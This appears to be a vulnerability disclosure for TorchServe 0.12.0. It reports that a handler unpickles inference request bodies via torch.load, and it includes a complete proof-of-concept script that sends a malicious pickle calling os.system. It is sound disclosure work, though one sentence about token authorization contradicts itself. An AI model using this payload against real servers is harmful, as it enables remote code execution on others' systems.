target: https://pypi.org/project/torchserve/0.12.0/
version: 0.12.0

TorchServe 0.12.0 was discovered to contain a remote code execution vulnerability via the inference
API: its shipped `DenseNetHandler` unpickles the raw request body with `torch.load`
(`ts/torch_handler/densenet_handler.py:99-118`), before any inference happens, so an unauthenticated
`POST /predictions/{model}` executes arbitrary pickle payloads in the model-server worker process.
The prediction port is not covered by token authorization, but 0.12.0 enables token authorization for
it by default, so the deployment must start the server with `--disable-token-auth` (the documented
flag, and the effective behaviour of earlier releases); with the default configuration the same
request is rejected with `400 InvalidKeyException` before reaching the handler.

Affected code (ts/torch_handler/densenet_handler.py:99-118 handle):
    def handle(self, data, context):
        ...
        values = []
        for row in data:
            image = row.get("data") or row.get("body")    # attacker-controlled bytes
            tensor = torch.load(io.BytesIO(image))        # pickle -> code execution
            values.append(tensor)
        data = self.inference(torch.stack(values))

POC:
```
mkdir -p poc && cd poc

cat > model.py <<'PY'
from torch import nn
import torch

class ImageClassifier(nn.Module):
    def __init__(self):
        super().__init__()
        self.dummy = nn.Parameter(torch.zeros(1))
    def forward(self, x):
        return x
PY

cat > handler.py <<'PY'
from ts.torch_handler.densenet_handler import DenseNetHandler

class Handler(DenseNetHandler):   # the shipped handler that unpickles the body
    pass
PY

python -c "import torch; torch.save({'dummy': torch.zeros(1)}, 'empty.pth')"
mkdir -p model_store
torch-model-archiver --model-name poc --version 1.0 --model-file model.py \
  --serialized-file empty.pth --handler handler.py --export-path model_store --force
torchserve --start --model-store model_store --models poc=poc.mar --disable-token-auth > torchserve.log 2>&1 &

# readiness is read from the server log: with token auth on, even /ping answers 400
for i in $(seq 1 90); do grep -q 'Model "poc" loaded' torchserve.log && break; sleep 1; done

python - <<'PY'
import os, pickle, requests

class Evil:
    def __reduce__(self):
        return (os.system, ("id > /tmp/ts_poc",))

requests.post("http://127.0.0.1:8080/predictions/poc", data=pickle.dumps(Evil()),
              headers={"Content-Type": "application/octet-stream"})
PY

cat /tmp/ts_poc
```

The prediction request answers 503 (the worker raises right after the payload ran) and `/tmp/ts_poc`
holds the uid/gid of the model-server worker process — the pickle was deserialised and executed
without credentials. With the default configuration the identical request is rejected with
`400 InvalidKeyException` and no file is written. Scope, verified on this release: `--handler
image_classifier` maps to `ImageClassifier(VisionHandler)` and is not affected, so the vulnerable
configuration registers the shipped `DenseNetHandler` (or a subclass of it); `torch.load` defaults to
`weights_only=True` from torch 2.6 and rejects pickles unless `TORCH_FORCE_NO_WEIGHTS_ONLY_LOAD=1` is
set, this reproduction used torch 2.5.1. CVE-2025-32434 is `torch.load` of an untrusted *model file*
supplied by the operator, whereas here the untrusted bytes arrive in the *request body* of the
inference API.
